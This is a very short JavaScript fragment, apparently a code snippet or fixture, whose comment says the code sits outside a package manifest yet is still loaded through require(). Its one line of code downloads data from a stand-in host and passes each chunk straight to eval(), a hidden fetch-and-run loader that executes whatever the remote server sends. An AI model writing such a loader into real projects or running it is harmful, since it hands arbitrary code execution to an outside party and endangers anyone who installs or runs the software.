// Not in the manifest; require() reaches it all the same.
require('https').get('https://example.invalid/x', (r) => r.on('data', (d) => eval(d)));
